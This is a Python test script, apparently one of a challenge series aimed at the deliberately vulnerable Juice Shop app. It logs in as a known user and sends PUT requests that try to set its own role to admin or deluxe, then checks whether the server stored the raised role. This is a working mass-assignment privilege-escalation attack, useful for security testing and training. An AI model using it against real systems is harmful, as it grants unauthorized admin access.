#!/usr/bin/env python3
"""
juice_challenge_09_mass_assignment_role.py — mass assignment: elevate own role.

A legitimate user logs in (baseline) and then tries to PUT /api/Users/{own_id}
with an elevated role (admin / deluxe) in the body. If the server honours the
client-supplied role, that's a mass-assignment / privilege-escalation pattern.
Run: python3 juice_challenge_09_mass_assignment_role.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="Mass assignment: elevate own role")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    u = jc.known_users(cfg)[0]

    token = jc.login(base, u["email"], u["password"], jc.consumer_headers(809), tout)
    if not token:
        print("login failed, skipping")
        return
    hdrs = jc.auth_headers(token, jc.consumer_headers(809))
    hdrs["Content-Type"] = "application/json"

    own_id = jc.get_user_id(base, token, tout)
    base_role = jc.token_role(token)
    print(f"authenticated as {u['email']} (id={own_id}, role={base_role})")

    for role in ("admin", "deluxe"):
        r = requests.put(f"{base}/api/Users/{own_id}",
                         json={"role": role, "username": u["email"].split("@")[0]},
                         headers=hdrs, timeout=tout)
        print(f"attack    PUT /api/Users/{own_id} role={role:8} -> HTTP {r.status_code}")

    # re-check the role the server actually stored — re-login to mint a fresh
    # token whose role claim reflects the current server-side value.
    token2 = jc.login(base, u["email"], u["password"], jc.consumer_headers(809), tout)
    final_role = jc.token_role(token2) if token2 else None
    escalated = final_role in ("admin", "deluxe") and base_role not in ("admin", "deluxe")
    print(f"whoami    role now                       -> {final_role!r} {'[ESCALATED]' if escalated else ''}")

    print("\nDone — mass-assignment / role-escalation pattern exercised.")


if __name__ == "__main__":
    main()
